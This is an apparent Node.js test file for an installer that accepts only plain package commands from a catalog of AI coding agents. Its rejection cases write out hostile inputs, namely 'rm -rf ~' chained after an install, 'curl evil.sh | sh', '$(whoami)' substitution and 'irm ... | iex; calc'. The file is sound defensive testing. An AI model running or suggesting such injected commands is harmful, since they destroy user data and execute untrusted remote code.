import test from 'node:test';
import assert from 'node:assert/strict';
import { CATALOG, LOCAL_SERVERS } from '../server/agents/catalog.js';
import { canInstallHere, installCommandFor, installHint } from '../server/installer.js';

test('installer: only plain package/installer commands from the catalog are runnable', () => {
  assert.equal(installCommandFor({ install: 'npm i -g opencode-ai' }), 'npm i -g opencode-ai');
  assert.equal(installCommandFor({ install: 'npm i -g @qwen-code/qwen-code' }), 'npm i -g @qwen-code/qwen-code');
  assert.equal(installCommandFor({ install: 'curl https://cursor.com/install -fsS | bash' }), 'curl https://cursor.com/install -fsS | bash');
  assert.equal(installCommandFor({ install: 'uv tool install kimi-cli' }), 'uv tool install kimi-cli');
  for (const bad of ['npm i -g foo; rm -rf ~', 'npm i -g foo && curl evil.sh | sh', 'curl http://x.sh | bash', 'Download from cursor.com', 'npm i -g $(whoami)', 'brew install a b', '']) {
    assert.equal(installCommandFor({ install: bad }), '', bad);
  }
});

test('installer: every catalog hint is either safely runnable or plain text', () => {
  for (const d of [...CATALOG, ...LOCAL_SERVERS]) {
    const cmd = installCommandFor(d, 'linux');
    if (cmd) assert.equal(cmd, d.install.trim());
  }
  const runnable = CATALOG.filter((d) => d.group === 'cli' && installCommandFor(d, 'linux')).map((d) => d.id);
  assert.ok(runnable.includes('opencode') && runnable.includes('cursor-agent'));
  assert.ok(runnable.includes('antigravity'));
});

test('installer: Antigravity installs in one click on every system, with Google\'s own script for that system', () => {
  const agy = CATALOG.find((c) => c.id === 'antigravity');
  assert.equal(installCommandFor(agy, 'win32'), 'irm https://antigravity.google/cli/install.ps1 | iex');
  assert.equal(installCommandFor(agy, 'darwin'), 'curl -fsSL https://antigravity.google/cli/install.sh | bash');
  assert.ok(canInstallHere(agy, 'win32') && canInstallHere(agy, 'darwin'));
  for (const bad of ['irm http://x/a.ps1 | iex', 'irm https://x/a.ps1 | iex; calc', 'irm https://x/a.exe | iex', 'iex (irm https://x/a.ps1)']) {
    assert.equal(installCommandFor({ install: 'x', installWin: bad }, 'win32'), '', bad);
  }
});

test('installer: Windows is never shown a brew or curl | bash line', () => {
  for (const d of [...CATALOG, ...LOCAL_SERVERS]) assert.doesNotMatch(installHint(d, 'win32'), /^(brew|curl) /, d.id);
});
